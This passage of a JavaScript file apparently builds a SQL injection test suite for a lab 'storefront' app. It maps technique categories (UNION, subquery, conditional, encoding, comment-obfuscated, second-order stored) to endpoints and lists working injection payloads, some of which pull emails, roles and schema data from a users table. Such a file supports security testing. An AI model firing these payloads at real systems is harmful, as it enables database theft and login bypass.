      '{"brand":"x\' UNION SELECT 1,DATABASE(),3-- "}',
      '{"category":"(SELECT 1)"}',
      '{"brand":"\'"}',
      '{"category":"1 AND 1=2"}',
      '{"brand":"x\' AND (SELECT 1)=1-- "}',
    ]),
  },
  'Subquery-Based': {
    endpoint: '/api/metadata/dbms', method: 'GET', location: 'query', parameter: 'query',
    payloads: p('query', [
      'DATABASE()',
      '(SELECT DATABASE())',
      'USER()',
      '@@version',
      'GTID_SUBSET(1,1)',
      '(SELECT COUNT(*) FROM users)',
      '(SELECT table_name FROM information_schema.tables LIMIT 1)',
      '1',
    ]),
  },
  'JOIN-Based': {
    endpoint: '/api/admin/users', method: 'GET', location: 'query', parameter: 'search',
    payloads: p('search', [
      'admin',
      "' OR 1=1-- ",
      "' UNION SELECT 1,email,role,4,5 FROM users-- ",
      "'-- ",
      "' OR role='admin'-- ",
      "'",
      "' AND 1=2-- ",
      "(SELECT 1)",
    ]),
  },
  'Conditional Expression': {
    endpoint: '/api/admin/orders', method: 'GET', location: 'query', parameter: 'status',
    payloads: p('status', [
      'pending',
      "pending' OR 1=1-- ",
      "pending' AND 1=1-- ",
      "pending' AND 1=2-- ",
      "' OR status=status-- ",
      "' OR role='admin'-- ",
      "'",
      "' OR IF(1=1,1,0)-- ",
    ]),
  },
  'REGEXP-Based': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      '^a',
      ".*' OR '1'='1",
      "^$' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,DATABASE()-- ",
      "^a'-- ",
      '^admin',
      "'",
      '[a-z]+',
      "^zzzz' AND '1'='2",
    ]),
  },
  'CAST/CONVERT-Based': {
    endpoint: '/api/invoices/lookup', method: 'GET', location: 'query', parameter: 'invoice_id',
    payloads: p('invoice_id', [
      '1',
      '1 OR 1=1',
      '-1 UNION SELECT 1,2,3,4,5',
      '1-- ',
      'CAST(1 AS CHAR)',
      'CONVERT(1,CHAR)',
      "'",
      '1 AND GTID_SUBSET(1,1)',
    ]),
  },
  'Character Encoding': {
    endpoint: S, method: 'GET', location: 'query', parameter: 'q',
    payloads: p('q', [
      'test',
      '%27 OR %271%27=%271',
      "ʼ OR 1=1-- ",
      '0x61646d696e',
      "test' OR '1'='1",
      '%2527 OR 1=1-- ',
      "тест' OR '1'='1",
      "'",
    ]),
  },
  'Whitespace/Comment': {
    endpoint: D, method: 'GET', location: 'query', parameter: 'id',
    payloads: p('id', [
      '1',
      "1'-- ",
      "1'#",
      "1'/**/OR/**/1=1-- ",
      "1'%0aOR%0a1=1-- ",
      "' OR 1=1-- ",
      "1'/*!OR*/1=1-- ",
      "'",
    ]),
  },
  'Second-Order Stored Data Variants': {
    endpoint: '/api/addresses', method: 'POST', location: 'body/json', parameter: 'address_line1',
    payloads: [
      { user_id: 1, address_line1: 'normal', city: 'LabCity', postal_code: '10001', country: 'US' },
      { user_id: 1, address_line1: 'normal', city: 'LabCity', postal_code: '10001', country: 'US' },
      { user_id: 2, address_line1: "' OR '1'='1", city: 'LabCity2', postal_code: '10001', country: 'US' },
      { user_id: 2, address_line1: "' OR '1'='1", city: 'LabCity2', postal_code: '10001', country: 'US' },
      { user_id: 3, address_line1: "' UNION SELECT 1,email,role FROM users-- ", city: 'LabCity3', postal_code: '10001', country: 'US' },
      { user_id: 3, address_line1: "' UNION SELECT 1,email,role FROM users-- ", city: 'LabCity3', postal_code: '10001', country: 'US' },
      { user_id: 4, address_line1: "admin'-- ", city: 'LabCity4', postal_code: '10001', country: 'US' },
      { user_id: 4, address_line1: "admin'-- ", city: 'LabCity4', postal_code: '10001', country: 'US' },
    ],
  },
};

const seen = {};
for (const test of cases) {
  const target = TARGETS[test.category];
  if (!target) continue;
  const index = seen[test.category] || 0;
  seen[test.category] = index + 1;
  const chosen = target.payloads[index] || target.payloads[0];
  const { _endpoint, _method, _location, _parameter, ...payload } = chosen;
  test.endpoint = _endpoint || target.endpoint;
  test.method = _method || target.method;
  test.location = _location || target.location;
  test.parameter = _parameter || target.parameter;
  test.payload = payload;
  test.target = 'storefront';
  delete test.rawPath;
}

module.exports = { cases, categories: [...new Set(cases.map(c=>c.category))] };
